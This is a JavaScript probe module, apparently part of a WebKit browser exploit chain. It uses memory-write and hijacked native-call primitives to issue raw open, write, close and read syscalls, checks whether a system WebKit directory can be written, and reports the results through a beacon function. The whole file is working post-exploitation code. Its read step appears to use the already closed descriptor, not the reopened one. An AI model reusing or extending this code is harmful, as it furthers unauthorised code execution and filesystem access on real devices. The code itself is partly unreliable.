// probe261 — is /user/system/webkit/webbrowser writable for regular files?
// bind() there returned EOPNOTSUPP (not EACCES), so the directory may be
// writable even though sockets are unsupported. If file create/write works,
// this is a writable WebKit data directory (new capability).
const P261_PATH = '/user/system/webkit/webbrowser/p261_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);
const P261_SYS_OPEN = 5;
const P261_SYS_WRITE = 4;
const P261_SYS_READ = 3;
const P261_SYS_CLOSE = 6;
const P261_O_RDWR_CREAT = 0x202; // O_RDWR | O_CREAT
const P261_O_RDONLY = 0;

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P261_path = 0, P261_msg = 0, P261_out = 0;
let P261_open = -2, P261_write = -2, P261_close = -2, P261_reopen = -2, P261_read = -2;

function P261_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P261_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P261_path = P261_str(P261_PATH);
  P261_msg = P261_str('AAAA');
  P261_out = malloc(0x10);
  for (let i = 0; i < 0x10; i++) write8(P261_out + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: P261_SYS_OPEN, address: t.syscall_wrapper, args: [P261_path, P261_O_RDWR_CREAT, 0x180], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P261_prev(1);
  const fd = fdN === null ? -1 : Number(fdN);
  return [
    { rax: P261_SYS_WRITE, address: t.syscall_wrapper, args: [fd, P261_msg, 4], tag: 'write' },
    { rax: P261_SYS_CLOSE, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { rax: P261_SYS_OPEN, address: t.syscall_wrapper, args: [P261_path, P261_O_RDONLY, 0], tag: 'reopen' },
    { rax: P261_SYS_READ, address: t.syscall_wrapper, args: [fd, P261_out, 4], tag: 'read' },
    { rax: P261_SYS_CLOSE, address: t.syscall_wrapper, args: [fd], tag: 'close2' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => {
    const off = base + 0xc000 + idx * 8;
    return stage_view.getUint32(off - base, true) | 0;
  };
  P261_open = P261_prev(1) === null ? -2 : Number(P261_prev(1));
  P261_write = g(1); P261_close = g(2); P261_reopen = g(3); P261_read = g(4);
  let hex = '';
  for (let i = 0; i < 4; i++) hex += ('0' + stage_view.getUint8(P261_out - base + i).toString(16)).slice(-2);
  beacon('P261', `open=${P261_open}|write=${P261_write}|close=${P261_close}|reopen=${P261_reopen}|read=${P261_read}|out=${hex}`);
}
